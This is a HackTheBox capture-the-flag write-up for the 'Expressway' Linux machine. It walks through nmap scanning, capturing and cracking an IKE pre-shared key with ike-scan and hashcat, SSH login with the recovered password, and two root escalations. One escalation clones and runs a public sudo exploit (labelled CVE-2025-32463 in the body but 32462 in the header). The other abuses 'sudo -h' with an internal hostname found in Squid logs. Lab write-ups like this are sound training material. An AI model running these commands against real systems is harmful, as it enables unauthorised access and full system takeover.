---
title: "Expressway HackTheBox Writeup: IKE Enumeration and Sudo Exploitation"
description: >-
  Expressway HackTheBox Easy Linux machine writeup covering Knowledge about
  enumerating and exploiting the IKE service, Linux system enumeration,
  Exploiting CVE-2025-32462, with practical enumeration, e
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - expressway
  - linux-system-enumeration
  - exploiting-cve-2025-32462
  - penetration-testing
  - privilege-escalation
---

# Expressway

{% embed url="https://app.hackthebox.com/machines/Expressway" %}

{% hint style="warning" %}
**Skills:**

* Knowledge about enumerating and exploiting the IKE service
* Linux system enumeration
* Exploiting CVE-2025-32462
{% endhint %}

#### **Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (52).png" alt="" width="563"><figcaption></figcaption></figure>

#### **VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (53).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Open Port Discovery with Nmap:**

The first step is to identify the exposed services. We perform a quick scan of TCP and UDP ports.

#### Scan TCP

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.129.238.52 -oG allPort
```

#### Scan UDP

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.129.238.52 -oG allPortsUDP
```

<figure><img src="../../../.gitbook/assets/image (54).png" alt=""><figcaption></figcaption></figure>

#### Service and Version Scan

After identifying the ports, we dig deeper into specific services:

* TCP : Port 22 (SSH)
* UDP : Ports 68, 69 (TFTP), 500 (ISAKMP/VPN), 4500 (IPsec-NAT-T)

```bash
nmap -sCV -p22 10.129.238.52 -oN targeted
```

```bash
nmap -sUCV -p 68,69,500,4500 10.129.238.52 -oN targetedUDP
```

<figure><img src="../../../.gitbook/assets/image (55).png" alt=""><figcaption></figcaption></figure>

### Intrusion : Exploitation IKE (VPN)

Port 500 UDP indicates a key exchange service (IKE). We are attempting to capture the Pre-Shared Key (PSK) using aggressive mode.

#### ID identification

We use `ike-scan` to check if aggressive mode is enabled:.

```bash
sudo ike-scan -A 10.129.238.52
```

* Result: Handshake successful. ID detected: `ike@expressway.htb`.

#### Capture and crack the PSK hash

<figure><img src="../../../.gitbook/assets/image (56).png" alt=""><figcaption></figcaption></figure>

```bash
sudo ike-scan -A -id ike@expressway.htb --pskcrack=expressway.psk 10.129.238.52
```

We extract the hash to attempt a brute force attack with the `rockyou.txt` dictionary.

```bash
hashcat expressway.psk /usr/share/wordlists/rockyou.txt
```

* Credentials obtained: `ike`: `freakingrockstarontheroad`

<figure><img src="../../../.gitbook/assets/image (57).png" alt=""><figcaption></figcaption></figure>

#### Initial Access

Connection via SSH with the credentials found:

```bash
ssh ike@10.129.238.52
```

## Privilege escalation

Two vectors have been confirmed to elevate privileges to root.

### Method 1: CVE-2025-32463 (Vulnerability Sudo)

Checking the sudo version with `sudo -V`, we see that the version is 1.9.17, which is vulnerable.

{% embed url="https://github.com/MohamedKarrab/CVE-2025-32463" %}

<figure><img src="../../../.gitbook/assets/image (58).png" alt=""><figcaption></figcaption></figure>

1. Clone the exploit:

```bash
git clone https://github.com/MohamedKarrab/CVE-2025-32463.git
cd CVE-2025-32463
```

Executing the compilation and exploitation scripts:

```bash
./mkall-dynamic.sh
./get_root.sh
```

<figure><img src="../../../.gitbook/assets/image (60).png" alt=""><figcaption></figcaption></figure>

### Method 2: Abuse of Proxy and Hostnames group

By auditing the user's groups, we see that we belong to the proxy group. We are looking for the associated files:

<figure><img src="../../../.gitbook/assets/image (61).png" alt=""><figcaption></figcaption></figure>

By examining the Squid logs (`/var/log/squid/access.log.1`)

```bash
find / -group proxy 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (62).png" alt=""><figcaption></figcaption></figure>

We discover an internal subdomain: `offramp.expressway.htb`.

```bash
cat /var/log/squid/access.log.1 | grep httpp
```

<figure><img src="../../../.gitbook/assets/image (63).png" alt=""><figcaption></figcaption></figure>

Checking the sudo policies for this specific domain we discover that we have full permissions:

```bash
sudo -h offramp.expressway.htb -l
```

Result: We can run any command as root in this host context.

<figure><img src="../../../.gitbook/assets/image (66).png" alt=""><figcaption></figcaption></figure>

**Final execution for Root:**

```bash
sudo -h offramp.expressway.htb /bin/bash
```

<figure><img src="../../../.gitbook/assets/image (67).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (65).png" alt="" width="524"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (64).png" alt="" width="389"><figcaption></figcaption></figure>
